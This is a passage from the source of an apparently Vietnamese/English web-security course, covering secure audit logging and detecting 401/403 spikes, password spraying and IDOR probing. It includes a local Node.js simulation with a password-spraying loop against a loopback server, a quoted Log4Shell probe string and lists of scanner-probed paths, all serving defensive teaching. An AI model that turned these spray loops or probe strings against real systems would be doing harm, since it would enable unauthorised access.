  <em>Gợi ý trả lời ngắn gọn:</em> Log kiểm toán bảo mật phải là JSON một dòng có cấu trúc, ghi đủ thời gian UTC, tên sự kiện cố định (vd <code>authz.access.denied</code>, <code>auth.login.failed</code>), kết quả (<code>outcome</code>), <code>actorId</code>, ID tài nguyên đích, phương thức/đường dẫn sạch, mã trạng thái, IP khách và <code>requestId</code> do máy chủ sinh. Tuyệt đối không chứa mật khẩu, password hash, JWT, session cookie, API key (kể cả trên query string và trong <code>err.config</code>), mã OTP hay thông tin thẻ thanh toán — đảm bảo bằng allowlist kết hợp che đệ quy tập trung.</li>
  <li><strong>"Làm sao gắn <code>requestId</code> vào mọi dòng log trong Node.js (hoặc Spring Boot) mà không phải truyền biến <code>req</code> xuống từng hàm dịch vụ — và cái bẫy lớn nhất là gì?"</strong><br>
  <em>Gợi ý trả lời ngắn gọn:</em> Ở Node.js dùng <code>AsyncLocalStorage</code> có sẵn trong <code>node:async_hooks</code>, khởi tạo trong middleware đầu vào bằng <code>requestContext.run(ctx, next)</code> để logger gọi <code>getStore()</code> tự động. Ở Spring Boot dùng <code>OncePerRequestFilter</code> kết hợp SLF4J <code>MDC.put(...)</code> và <em>luôn</em> gọi <code>MDC.clear()</code> trong khối <code>finally</code> để tránh luồng tái sử dụng làm rò ngữ cảnh sang request khác. Bẫy thứ hai là tin nguyên <code>X-Request-Id</code> từ internet: chỉ chấp nhận <code>X-Request-Id</code> từ reverse proxy tin cậy đã ghi đè nó (còn lại tự sinh UUID phía máy chủ), và tách mã trace của client sang header <code>X-Client-Trace-Id</code> đã kiểm regex chặt.</li>
  <li><strong>"Đồng đội viết <code>console.log('[WARN] login failed for ' + req.body.username)</code>. Không hề có mật khẩu ở đây — sao vẫn là lỗi bảo mật?"</strong><br>
  <em>Gợi ý trả lời ngắn gọn:</em> Ba rủi ro rõ rệt: (1) <strong>Chèn giả dòng log (Log Injection / CRLF — <code>CWE-117</code>)</strong>: kẻ xấu chèn <code>&#92;r&#92;n</code> để tạo dòng giả <code>auth_success</code> hoặc chèn mã ANSI phá terminal; (2) <strong>Tràn ổ đĩa (Log Flooding DoS)</strong>: chuỗi <code>username</code> dài 1 MB không bị cắt ngắn sẽ làm đầy đĩa VPS; (3) Log chuỗi tự do rất khó truy vấn và dễ gãy luật cảnh báo SIEM. Cách sửa là lọc ký tự điều khiển, cắt ngắn độ dài và xuất JSON một dòng.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li>Chạy lần lượt cả 4 script cục bộ từ thư mục làm việc hiện tại: <code>node chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code>, <code>node chay/sec-9-1-log/02-log-injection-forging.mjs</code>, <code>node chay/sec-9-1-log/03-request-id-tracing.mjs</code> và <code>node chay/sec-9-1-log/04-log-leak-scanner.mjs</code>. Đọc kỹ từng dòng output.</li>
  <li>Mở tệp <code>chay/sec-9-1-log/01-leaky-vs-redacted-app.mjs</code> và thêm một trường bí mật mới vào body của request <code>/login</code>: <code>refreshToken: "rt_live_supersecret999"</code>, cùng một tham số query <code>reset_token=rst_123456</code> vào <strong>cả</strong> URL của <code>/profile</code> lẫn <code>downstreamErr.config.url</code> trong <code>/transfer</code>. Chạy thử rồi đối chiếu hai dòng kết quả: <code>sanitizeUrlPath</code> <strong>sẽ bắt được</strong> <code>reset_token</code> ở <code>/profile</code> (nhờ <code>isSensitiveKey</code> khớp chuỗi con <code>token</code>), còn <code>redactString</code> <strong>sẽ KHÔNG bắt được</strong> <code>reset_token=</code> trong <code>upstreamUrl</code> (vì regex đang đòi <code>token=</code> đứng sát ngay sau <code>?</code> hoặc <code>&amp;</code>, bị vướng <code>reset_</code>). Sau khi đối chiếu xong, hãy đổi regex tham số query trong <code>redactString</code> thành <code>([?&amp;][&#92;w.-]*(?:token|key|secret|password|sig)[&#92;w.-]*=)([^&amp;#&#92;s]+)</code> để bắt cả các tên ghép như <code>reset_token</code>.</li>
  <li>Mở tệp <code>chay/sec-9-1-log/04-log-leak-scanner.mjs</code> và thêm 2 luật mới vào mảng <code>LEAK_RULES</code> cho hai chuỗi chim mồi vừa tạo (<code>rt_live_supersecret999</code> và <code>rst_123456</code>). Chạy lại Demo 1 (ghi đè ra <code>01-leaky-vs-redacted-app.txt</code>) rồi chạy lại Demo 4.</li>
  <li>Trong <code>chay/sec-9-1-log/03-request-id-tracing.mjs</code>, thêm một request thứ 3 chạy song song trong <code>Promise.all</code> cho <code>usr_3001</code> với header <code>x-client-trace-id</code> hợp lệ, rồi kiểm tra việc lọc theo <code>resB.requestId</code> vẫn tách sạch đúng 3 sự kiện của kẻ tấn công <code>usr_2077</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Demo 4 in ra đủ <code>[PASS] Demo 1 SAFE_REDACTED JSON logs</code>, <code>[PASS] Demo 2 SAFE_JSON logs</code>, <code>[PASS] Demo 3 AsyncLocalStorage correlated JSON logs</code> và kết thúc bằng <code>safe_findings=0</code>, đồng thời vẫn bắt được cả hai bí mật chim mồi mới của bạn trong khối <code>VULNERABLE</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Security Audit Log (Nhật ký kiểm toán bảo mật)</span><span class="v">Bản ghi có cấu trúc về các quyết định bảo mật (đăng nhập, chặn 403, đổi vai trò/mật khẩu) phục vụ phát hiện và điều tra sự cố.</span></div>
  <div class="kv"><span class="k">Structured Logging / NDJSON (Log JSON có cấu trúc)</span><span class="v">Xuất mỗi dòng log là đúng một đối tượng JSON hợp lệ để máy móc lọc, đếm và bật cảnh báo chính xác không cần regex dễ vỡ.</span></div>
  <div class="kv"><span class="k">Redaction / Masking (Che dữ liệu nhạy cảm)</span><span class="v">Tự động thay thế bí mật (mật khẩu, JWT, cookie, API key) bằng <code>[REDACTED]</code> hoặc che một phần trước khi ghi log ra ngoài.</span></div>
  <div class="kv"><span class="k">CWE-532 (Ghi thông tin nhạy cảm vào tệp log)</span><span class="v">Mã định danh nhóm lỗ hổng để lọt thông tin xác thực, token hoặc dữ liệu cá nhân vào nhật ký hệ thống.</span></div>
  <div class="kv"><span class="k">Log Injection / CWE-117 (Chèn giả dòng log)</span><span class="v">Nhét ký tự xuống dòng (<code>&#92;r&#92;n</code>) hoặc mã ANSI vào dữ liệu đầu vào để giả mạo dòng log mới hoặc làm rối công cụ đọc log.</span></div>
  <div class="kv"><span class="k">Request ID / Correlation ID (Mã định danh yêu cầu)</span><span class="v">Mã duy nhất do máy chủ sinh gắn vào mọi dòng log của một request để ghép lại trọn vẹn hành trình giữa nhiều request chạy song song.</span></div>
  <div class="kv"><span class="k">AsyncLocalStorage / MDC (Truyền ngữ cảnh theo luồng)</span><span class="v">Cơ chế có sẵn trong Node.js (<code>node:async_hooks</code>) và Java SLF4J giúp mang <code>requestId</code> xuyên qua các hàm tầng sâu mà không phải truyền biến <code>req</code> khắp nơi.</span></div>
  <div class="kv"><span class="k">PII (Dữ liệu định danh cá nhân)</span><span class="v">Thông tin nhận diện ra một con người cụ thể (email, số điện thoại, CCCD, IP đầy đủ); cần tối thiểu hoá hoặc giả danh trong log theo luật bảo vệ dữ liệu.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>OWASP A09:2025 Security Logging and Alerting Failures</strong> xảy ra khi bạn ghi log quá ít (mù hoàn toàn lúc có sự cố) hoặc ghi bừa thiếu cấu trúc không thể truy vấn và bật cảnh báo.</li>
  <li>Luôn ghi đủ các <strong>quyết định bảo mật</strong> (đăng nhập thất bại, MFA, đổi mật khẩu/vai trò, chặn 403 sai chủ sở hữu, thu hồi phiên) dưới dạng <strong>JSON một dòng có cấu trúc</strong> kèm tên sự kiện thống nhất.</li>
  <li><strong>Tuyệt đối không ghi log bí mật hay PII thô</strong> — không mật khẩu, password hash, Bearer JWT, cookie, mã OTP, token trên query string hay <code>err.config</code> (<code>CWE-532</code>). Kết hợp danh sách cho phép (allowlist) với bộ che đệ quy tập trung.</li>
  <li>Chặn đứng <strong>chèn giả dòng log (<code>CWE-117</code>)</strong> và tràn đĩa bằng cách gỡ ký tự điều khiển/ANSI, cắt ngắn trường dữ liệu người dùng và xuất JSON nghiêm ngặt.</li>
  <li>Thống nhất một <strong><code>requestId</code></strong> do hệ thống tin cậy (Nginx ghi đè qua <code>proxy_set_header X-Request-Id $request_id;</code> và app chỉ tin từ proxy đó, hoặc app tự sinh UUID mới), truyền xuyên suốt bằng <code>AsyncLocalStorage</code> (Node.js) hoặc <code>MDC</code> kèm <code>finally { MDC.clear(); }</code> (Spring Boot), và tách mã trace tuỳ chọn từ client sang header <code>X-Client-Trace-Id</code> đã kiểm chặt.</li>
  <li>Kiểm chứng log không rò rỉ một cách tự động trong CI bằng <strong>test bí mật chim mồi</strong> (Demo 4) — rồi bước sang <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a> để biến những dòng log sạch này thành radar phát hiện tấn công theo thời gian thực!</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Danh sách chính thức</span><span class="lc-sub">Đọc mục A09:2025 Security Logging and Alerting Failures cùng toàn bộ bảng phân loại rủi ro cập nhật 2025.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Tài liệu checklist chuẩn ngành cho lập trình viên: ghi sự kiện nào, loại bỏ dữ liệu nào và cách chống Log Injection.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Vocabulary_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Vocabulary Cheat Sheet</span><span class="lc-sub">Quy ước đặt tên sự kiện chuẩn (xác thực, phân quyền, kiểm đầu vào, phiên) để log sẵn sàng đưa vào SIEM.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/async_context.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Node.js — Asynchronous Context Tracking (AsyncLocalStorage)</span><span class="lc-sub">Hướng dẫn API chính thức để truyền Request ID xuyên suốt các lời gọi async mà không phải chuyền req qua từng tầng hàm.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/532.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-532 — Ghi thông tin nhạy cảm vào tệp log</span><span class="lc-sub">Định nghĩa chính thức, hậu quả thực tế và hướng phòng ngừa nhóm lỗ hổng làm lộ bí mật qua log.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/117.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-117 — Không trung hoà đầu ra khi ghi log</span><span class="lc-sub">Phân tích kỹ thuật lỗi Log Injection và CRLF Log Forging trên các framework web và công cụ đọc log.</span></span>
</a>
<a class="link-card" href="/courses/log-tu-a-den-z">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">Khoá học liên quan: Đọc và làm chủ Log từ A–Z</span><span class="lc-sub">Đọc thêm để luyện kỹ năng đọc log Nginx, Docker, PostgreSQL và Node.js bài bản khi debug hệ thống thật.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 9.2 — Phát hiện tấn công</span><span class="lc-sub">Dùng chính bộ log JSON sạch bạn vừa xây để phát hiện tăng đột biến 401/403, quét đường dẫn và bật cảnh báo.</span></span>
</a>
</div>
`,
    },
    {
      title: "9.2 — Detecting attacks|||9.2 — Phát hiện tấn công",
      slug: "sec-9-2-phat-hien",
      type: "LESSON",
      isFreePreview: true,
      description: "Phát hiện tấn công web sớm từ log và lưu lượng HTTP: nhận diện tăng đột biến 401/403, dò quét đường dẫn (path scanning), phân biệt nhiễu với tấn công thật và thiết kế cảnh báo chống mệt mỏi cảnh báo.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Lesson 9.2 · Logging, monitoring &amp; incident response</span>
<h2>Logs nobody watches are just a diary written after the burglary</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Lesson 9.1</a>, you built structured security logs with a <code>requestId</code> while keeping passwords and tokens out of your log files. Yet writing clean logs is only half the job. In OWASP Top 10:2025, <strong>A09:2025 Security Logging and Alerting Failures</strong> (renamed from A09:2021 Security Logging and Monitoring Failures) puts <em>Alerting</em> right in the title for a simple reason: if an attacker probes your API at 3 AM and nobody gets notified, those spotless JSON logs only help you write a post-mortem weeks later. By the end of this lesson, you will run live local detection demos on <code>127.0.0.1</code> to spot <strong>401/403 spikes</strong> (password spraying, distributed brute force, and IDOR probing) and <strong>path scanning</strong> (canary probes and directory enumeration), parse <code>nginx</code> JSON logs while defeating <code>X-Forwarded-For</code> spoofing, design a deduplicated alerting pipeline that avoids alert fatigue, and wire equivalent event-based detection in Spring Boot.</p>

<h3>1. Why writing logs is not the same as detecting attacks</h3>
<p>Think of security logging like <strong>installing a CCTV camera that records onto an SD card inside a locked drawer</strong>. Everything is faithfully captured — yet if someone tries fifty keys on your front door at 2 AM, the camera never taps you on the shoulder. You only open the drawer weeks later after your laptop disappears. <strong>Attack detection</strong> is the motion-and-tamper sensor attached to that feed: it watches live behaviour, ignores a stray cat walking across the yard (background internet noise / <em>false positives</em>), and rings the right alarm the moment someone rattles the lock repeatedly or breaks in.</p>
<p>This gap shows up immediately when you deploy a real web app (such as Next.js + Express + nginx in Docker on a VPS, a university capstone like SWP391, or a service during OJT). Within minutes of a VPS getting a public IPv4 address or domain name, automated bots across the internet begin knocking on <code>/.env</code>, <code>/.git/config</code>, <code>/wp-login.php</code>, and <code>/api/login</code>. Your Express route may diligently return <code>401</code>, <code>403</code>, or <code>404</code>, and nginx writes every line to disk — yet if no rule counts those patterns over time, you have zero visibility while an attacker quietly tests stolen credentials or probes for missing ownership checks.</p>
<p><strong>What if an attacker finds a weak password or an IDOR bug tonight and you have no alerts?</strong> The time between initial intrusion and discovery — called <strong>dwell time</strong> — stretches from minutes into weeks or months. During that silent window, an attacker can dump user tables, harvest session tokens, or plant a backdoor account. Cutting dwell time down to minutes is the entire purpose of attack detection, handing off a clear signal to the incident-response playbook you will build in <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Lesson 9.3</a>.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Collect structured events</span><span class="lz-d">Emit JSON logs from both edge (<code>nginx</code>) and app (Express / Spring Boot) with <code>requestId</code>, status code, route template, and <code>userId</code> (Lesson 9.1).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Normalise &amp; enrich</span><span class="lz-d">Extract the real client IP from your trusted reverse proxy (never raw untrusted headers) and group dynamic URLs like <code>/api/orders/1002</code> cleanly.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Aggregate in sliding windows</span><span class="lz-d">Count events over rolling 1-minute, 5-minute, and 1-hour windows across three axes: per IP, per account, and global baseline.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Evaluate behavioural rules</span><span class="lz-d">Trigger signals on 401/403 spikes, canary path probes, directory sweeps, revoked-session replay, or a 401 burst followed by a sudden <code>200 OK</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Deduplicate &amp; route alert</span><span class="lz-d">Suppress repeat storms with cooldowns, route by severity (digest vs team chat vs urgent page), and attach sample <code>requestId</code>s plus a runbook link.</span></div>
</div>

<div class="note-ct"><strong>Lesson from real student production incidents:</strong> In a real student web project running in production, three separate security fixes highlight why active detection matters alongside patching: (1) when a code review uncovered an OAuth pre-account hijacking bug (unverified email accounts kept their old password after OAuth merge), the incident log honestly noted <em>"no signs of exploitation seen (logs not checked yet)"</em> — because passive logs without alerts cannot tell you immediately whether anyone probed the flaw; (2) when session revocation was fixed so old tokens return <code>401 SESSION_REVOKED</code> after a password change or <code>/auth/logout-all</code>, watching for bursts of <code>SESSION_REVOKED</code> from an unexpected IP becomes a high-signal indicator that someone is still replaying a leaked token; and (3) when a presigned-upload completion route was hardened to verify object ownership and return <code>403 KEY_NOT_OWNED</code>, repeated <code>KEY_NOT_OWNED</code> responses from one account immediately reveal active IDOR probing.</div>

<h3>2. The attacker's angle: four real incidents of missed detection and ignored alerts</h3>
<p>Real-world breaches rarely succeed because a company owned zero security logs. Most often, either the monitoring sensor quietly broke, or the team drowned in noisy alerts and stopped reading them:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> Attackers exploited an unpatched web framework flaw and exfiltrated sensitive personal data over more than two months (from May until late July 2017). According to U.S. government oversight investigations, an expired TLS certificate on an internal traffic-inspection appliance left Equifax's network monitoring blind to the outbound data theft until the certificate was finally renewed. <em>Defence lesson:</em> a detection pipeline that silently stops working is as dangerous as having none — you must periodically verify that alerts still fire.</li>
<li><strong>Target (2013 — holiday payment-card breach):</strong> Security appliances deployed inside Target's network actually detected the attackers' malware and generated alerts. However, those alerts were buried inside a flood of routine notifications (<strong>alert fatigue</strong>) and were not acted upon promptly while payment card data was stolen during November–December 2013. <em>Defence lesson:</em> firing hundreds of low-value notifications trains humans to mute the channel; fewer, sharper alerts save breaches.</li>
<li><strong>Log4Shell (December 2021 — <code>CVE-2021-44228</code>, Apache Log4j2):</strong> Within hours of public disclosure, automated scanners swept the entire internet spraying <code>&#36;{jndi:ldap://...}</code> strings inside HTTP headers (<code>User-Agent</code>, <code>X-Forwarded-For</code>) and URL queries. Even servers not running Java were hammered with scanning traffic. <em>Defence lesson:</em> internet-wide scanning is constant background weather; your alerting must separate harmless <code>404</code> scanner chatter from probes hitting live sensitive endpoints.</li>
<li><strong>MOVEit Transfer (May 2023 — <code>CVE-2023-34362</code>, SQL injection):</strong> Attackers automated scanning for exposed MOVEit endpoints and dropped a custom web shell named <code>human2.aspx</code> (tracked by Mandiant as <strong>LEMURLOOT</strong>). Unexpected HTTP requests to <code>/human2.aspx</code> appeared directly in web-server access logs, and both Progress Software and CISA advised defenders to hunt for the <code>human2.aspx</code> file and log entries targeting it as primary indicators of compromise. <em>Defence lesson:</em> monitoring web logs for unexpected paths, newly appearing web-shell endpoints, and anomalous access patterns helps you spot intrusions quickly instead of waiting for ransom notices.</li>
</ul>

<h3>3. Spikes in 401 and 403 — distinguishing Brute Force, Password Spraying, and IDOR</h3>
<p>Two HTTP status codes carry the richest security signal in almost every backend API:</p>
<ul>
<li><strong><code>401 Unauthorized</code> (Unauthenticated):</strong> The server does not accept who you claim to be — wrong password, expired/tampered JWT, missing cookie, or revoked session (such as <code>401 SESSION_REVOKED</code>). An occasional <code>401</code> is completely normal (a user mistypes a password or returns with an expired cookie). A <em>burst</em> of <code>401</code>s tells you either a broken client deploy is looping or someone is attacking authentication.</li>
<li><strong><code>403 Forbidden</code> (Authorisation denied):</strong> The server <em>knows</em> who the logged-in user is, and explicitly refuses the action — trying to read another user's order, calling an admin endpoint as a student, or completing an upload with someone else's key (<code>403 KEY_NOT_OWNED</code>). In a well-built frontend, normal users rarely trigger repeated <code>403</code>s because buttons they cannot use are not shown. Therefore, a burst of <code>403</code>s from one authenticated account is one of the highest-signal indicators of <strong>IDOR / BOLA probing</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Lesson 3.1</a>) or <strong>privilege escalation probing</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">Lesson 3.2</a>).</li>
</ul>

<p>To tell different attacks apart — instead of lumping all <code>401</code>s into one blind counter — group events along <strong>four detection axes covering five distinct attack patterns</strong> (note how <em>password spraying</em> and <em>credential stuffing</em> behave differently, as introduced in <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4</a>):</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">1 IP &rarr; 1 account (many 401s)</span><span class="lz-v"><strong>Direct brute force:</strong> guessing many passwords against one target account. Caught by per-<code>(ip, account)</code> sliding window and login rate limiting (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Lesson 4.4</a>).</span></div>
<div class="lz-layer"><span class="lz-k">1 IP &rarr; many accounts (1 common password)</span><span class="lz-v"><strong>Password spraying:</strong> trying 1–2 common passwords (like <code>Password123!</code>) across dozens of accounts so each account only sees 1 failure — bypassing per-account lockouts! Caught by counting <strong>distinct failed accounts per IP</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Many IPs &rarr; many accounts (leaked pairs, 1 try each)</span><span class="lz-v"><strong>Credential stuffing:</strong> replaying breached email/password pairs leaked from other sites, typically attempting each account only once while rotating across many IPs. Caught by watching for an unusually <strong>high <code>401</code> failure ratio</strong> combined with distributed login volume above baseline (plus sudden <code>200 OK</code> logins from unfamiliar IPs/ASNs).</span></div>
<div class="lz-layer"><span class="lz-k">Many IPs &rarr; 1 or many accounts (volume surge)</span><span class="lz-v"><strong>Distributed botnet attack:</strong> each proxy IP sends only 1–2 requests, staying under per-IP thresholds. Caught by a <strong>global <code>401</code> baseline anomaly</strong> (sudden jump above normal per-minute traffic).</span></div>
<div class="lz-layer"><span class="lz-k">1 logged-in user &rarr; many 403s</span><span class="lz-v"><strong>IDOR / privilege probing:</strong> a valid user manually or programmatically swaps IDs (<code>/api/orders/1002</code>, <code>1003</code>, <code>1004</code>...) or probes <code>/api/admin/*</code>. Caught by counting <strong>distinct denied paths per <code>userId</code></strong>.</span></div>
</div>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lesson:</strong> Every attack simulation below runs strictly locally against our own temporary HTTP server bound to <code>127.0.0.1</code> (loopback) and shuts down immediately with <code>server.close()</code>. Never run login-spraying, brute-force, or path-scanning scripts against any server, website, or school/company system you do not own or hold explicit written permission to test.</div>

<div class="callout danger"><strong>Lab simulation warning — never copy <code>x-trusted-client-ip</code> or <code>x-demo-user</code> into production!</strong> In Demos 1 and 2 below, the local test script sends these two headers itself purely to simulate multiple source IPs and logged-in accounts from <code>127.0.0.1</code>. Any real attacker can forge arbitrary HTTP request headers. In production, always obtain user identity from a verified server-side session or signed JWT, and extract client IP only from a properly configured trusted reverse proxy (see the Trap right below Demo 1).</div>

<p>Let us see these patterns live on your machine. Quick JavaScript note before reading the code: <code>new Map()</code> stores key-value pairs where keys can be IPs or user IDs (<code>map.get(k)</code>, <code>map.set(k, v)</code>); <code>new Set(array)</code> automatically deduplicates items so <code>distinctEmails.size</code> tells us how many <em>unique</em> accounts an IP targeted; and <code>list.shift()</code> drops timestamps older than 60 seconds from the front of the array to form a <strong>sliding window</strong>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-2-phat-hien/01-detect-401-403-spikes.mjs</span>
<span class="tok-comment">// Local demo on 127.0.0.1:18592 — detect 401 (password spraying / distributed spike)</span>
<span class="tok-comment">// and 403 (IDOR / privilege probing) using a sliding-window detector.</span>
import http from 'node:http';

const PORT = 18592;
const WINDOW_MS = 60_000;

<span class="tok-comment">// In-memory sliding-window state</span>
const authFailuresByIp = new Map(); <span class="tok-comment">// ip -&gt; [{ ts, email }]</span>
const authzDenialsByUser = new Map(); <span class="tok-comment">// userId -&gt; [{ ts, path }]</span>
const global401Timestamps = [];
const alerts = [];

function pruneOld(list, now) {
  while (list.length &gt; 0 &amp;&amp; now - list[0].ts &gt; WINDOW_MS) {
    list.shift();
  }
}

function record401(ip, email, requestId) {
  const now = Date.now();
  if (!authFailuresByIp.has(ip)) authFailuresByIp.set(ip, []);
  const list = authFailuresByIp.get(ip);
  list.push({ ts: now, email });
  pruneOld(list, now);

  global401Timestamps.push({ ts: now });
  pruneOld(global401Timestamps, now);

  const distinctEmails = new Set(list.map((e) =&gt; e.email));
  if (distinctEmails.size &gt;= 5) {
    alerts.push({
      severity: 'HIGH',
      rule: 'PASSWORD_SPRAYING',
      ip,
      distinctAccounts: distinctEmails.size,
      total401: list.length,
      sampleRequestId: requestId,
    });
  }

  <span class="tok-comment">// Using === fires once right when the threshold is crossed (crude dedup);</span>
  <span class="tok-comment">// in production, use &gt;= with a cooldown window like Demo 3.</span>
  if (global401Timestamps.length === 12) {
    alerts.push({
      severity: 'HIGH',
      rule: 'GLOBAL_401_SPIKE',
      total401InWindow: global401Timestamps.length,
      sampleRequestId: requestId,
    });
  }
}

function record403(userId, path, requestId) {
  const now = Date.now();
  if (!authzDenialsByUser.has(userId)) authzDenialsByUser.set(userId, []);
  const list = authzDenialsByUser.get(userId);
  list.push({ ts: now, path });
  pruneOld(list, now);

  const distinctPaths = new Set(list.map((e) =&gt; e.path));
  if (distinctPaths.size &gt;= 4) {
    alerts.push({
      severity: 'HIGH',
      rule: 'IDOR_OR_AUTHZ_PROBING',
      userId,
      distinctDeniedPaths: distinctPaths.size,
      total403: list.length,
      sampleRequestId: requestId,
    });
  }
}

<span class="tok-comment">// Local demo users &amp; orders (hardcoded for offline lab only)</span>
const USERS = {
  'an@fpt.demo': { id: 'u-101', pass: 'AnStrong!2026', role: 'student' },
  'binh@fpt.demo': { id: 'u-102', pass: 'BinhStrong!2026', role: 'student' },
  'chi@fpt.demo': { id: 'u-103', pass: 'ChiStrong!2026', role: 'student' },
  'dung@fpt.demo': { id: 'u-104', pass: 'DungStrong!2026', role: 'student' },
  'em@fpt.demo': { id: 'u-105', pass: 'EmStrong!2026', role: 'student' },
};
const ORDERS = { '1001': 'u-101', '1002': 'u-102', '1003': 'u-103', '1004': 'u-104', '1005': 'u-105' };

let reqCounter = 0;

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (chunk) =&gt; { raw += chunk; });
    req.on('end', () =&gt; {
      try { resolve(JSON.parse(raw || '{}')); } catch { resolve({}); }
    });
  });
}

const server = http.createServer(async (req, res) =&gt; {
  const requestId = 'req-' + String(++reqCounter).padStart(4, '0');
  <span class="tok-comment">// LAB SIMULATION ONLY: never trust client-sent IP headers in production; read from a trusted proxy.</span>
  const clientIp = req.headers['x-trusted-client-ip'] || req.socket.remoteAddress;
  const url = new URL(req.url, 'http://127.0.0.1');

  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/login') {
    const body = await readJson(req);
    const user = USERS[body.email];
    if (!user || user.pass !== body.password) {
      record401(clientIp, body.email || 'unknown', requestId);
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'INVALID_CREDENTIALS', requestId }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ ok: true, userId: user.id, requestId }));
  }

  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
    <span class="tok-comment">// LAB SIMULATION ONLY: in production, derive userId from a verified session or signed JWT!</span>
    const userId = req.headers['x-demo-user'] || '';
    const orderId = url.pathname.split('/').pop();
    if (!userId) {
      record401(clientIp, 'no-session', requestId);
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
    }
    if (ORDERS[orderId] !== userId) {
      record403(userId, url.pathname, requestId);
      res.writeHead(403, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ error: 'FORBIDDEN_NOT_OWNER', requestId }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(JSON.stringify({ orderId, owner: userId, requestId }));
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
});

async function runSimulation() {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  console.log('=== PHASE 1: Normal user traffic (1 typo + valid reads) ===');
  await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '203.0.113.10' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'wrong-once-by-mistake' }),
  });
  await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '203.0.113.10' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'AnStrong!2026' }),
  });
  await fetch(&#96;&#36;{base}/api/orders/1001&#96;, {
    headers: { 'x-demo-user': 'u-101', 'x-trusted-client-ip': '203.0.113.10' },
  });
  console.log('Alerts after normal traffic:', alerts.length);

  console.log('&#92;n=== PHASE 2: Password spraying (1 IP tries 1 password across 5 accounts) ===');
  for (const email of Object.keys(USERS)) {
    const r = await fetch(&#96;&#36;{base}/api/login&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-trusted-client-ip': '198.51.100.77' },
      body: JSON.stringify({ email, password: 'Password123!' }),
    });
    console.log(&#96;  Spray &#36;{email} -&gt; HTTP &#36;{r.status}&#96;);
  }

  console.log('&#92;n=== PHASE 3: IDOR probing (logged-in u-101 probes 4 others orders) ===');
  for (const oid of ['1002', '1003', '1004', '1005']) {
    const r = await fetch(&#96;&#36;{base}/api/orders/&#36;{oid}&#96;, {
      headers: { 'x-demo-user': 'u-101', 'x-trusted-client-ip': '203.0.113.10' },
    });
    console.log(&#96;  Probe /api/orders/&#36;{oid} as u-101 -&gt; HTTP &#36;{r.status}&#96;);
  }

